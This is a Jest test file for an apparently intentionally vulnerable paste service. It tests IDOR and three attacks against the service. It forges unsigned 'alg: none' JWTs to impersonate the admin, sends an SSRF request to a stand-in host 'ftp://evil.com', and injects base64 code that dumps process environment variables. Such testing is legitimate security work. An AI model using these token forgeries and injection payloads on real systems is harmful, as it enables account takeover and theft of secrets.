const axios = require('axios');
const fs = require('fs');

process.env.NODE_ENV = 'test';
process.env.DB_PATH = './data/gap_tests.sqlite';

const app = require('./index');
const { invoke, bearer } = require('./testHelper');
jest.mock('axios');

describe('SpiderBin Enterprise v2.4.1 - Gap Analysis Suite', () => {
    let userAToken;
    beforeAll(async () => {
        await app.ready;
        const resA = await invoke(app, {
            method: 'POST',
            path: '/api/auth/login',
            body: { username: 'reader', password: 'Welcome1' }
        });
        userAToken = resA.body.token;
    });

    afterAll(async () => {
        await app.closeDatabase();
        if (fs.existsSync(process.env.DB_PATH)) fs.unlinkSync(process.env.DB_PATH);
    });

    describe('JWT Identity Theft', () => {
        test('Forge identity of a specific user ID', async () => {
            // Forge token for ID 1 (Admin) even if we didn't know the username
            const header = Buffer.from(JSON.stringify({ alg: 'none' })).toString('base64').replace(/=/g, '');
            const payload = Buffer.from(JSON.stringify({ id: 1, role: 'user' })).toString('base64').replace(/=/g, '');
            const token = `${header}.${payload}.`;

            const res = await invoke(app, {
                method: 'GET',
                path: '/api/users/me',
                headers: bearer(token)
            });
            
            expect(res.statusCode).toBe(200);
            expect(res.body.id).toBe(1);
            expect(res.body.username).toBe('admin');
        });
    });

    describe('Advanced IDOR (Multi-User)', () => {
        test('User A creates private paste, Guest cannot access it', async () => {
            const createRes = await invoke(app, {
                method: 'POST',
                path: '/api/pastes',
                headers: bearer(userAToken),
                body: { content: 'User A Secret', is_private: 1 }
            });
            
            const pasteId = createRes.body.id;

            const viewRes = await invoke(app, {
                method: 'GET',
                path: `/api/pastes/${pasteId}`
            });
            expect(viewRes.statusCode).toBe(401); // Blocked
        });
    });

    describe('SSRF Protocol Probing', () => {
        test('SSRF tool handles non-standard errors gracefully', async () => {
            axios.get.mockRejectedValue(new Error('Connection refused'));
            
            // Forge admin to access SSRF
            const header = Buffer.from(JSON.stringify({ alg: 'none' })).toString('base64').replace(/=/g, '');
            const payload = Buffer.from(JSON.stringify({ role: 'admin' })).toString('base64').replace(/=/g, '');
            const adminToken = `${header}.${payload}.`;

            const res = await invoke(app, {
                method: 'GET',
                path: '/api/admin/import',
                headers: bearer(adminToken),
                query: { url: 'ftp://evil.com' }
            });
            
            expect(res.statusCode).toBe(500);
            expect(res.body.error).toBe('Failed to import');
        });
    });

    describe('RCE Environment Exfiltration', () => {
        test('RCE can access environment variables', async () => {
             // Forge admin
            const header = Buffer.from(JSON.stringify({ alg: 'none' })).toString('base64').replace(/=/g, '');
            const payload = Buffer.from(JSON.stringify({ role: 'admin' })).toString('base64').replace(/=/g, '');
            const adminToken = `${header}.${payload}.`;

            const code = " JSON.stringify(process.env) ";
            const theme = Buffer.from(code).toString('base64');

            const res = await invoke(app, {
                method: 'POST',
                path: '/api/admin/render',
                headers: bearer(adminToken),
                body: { theme }
            });
            
            expect(res.statusCode).toBe(200);
            const env = JSON.parse(res.body.result);
            expect(env).toHaveProperty('NODE_ENV', 'test');
        });
    });
});
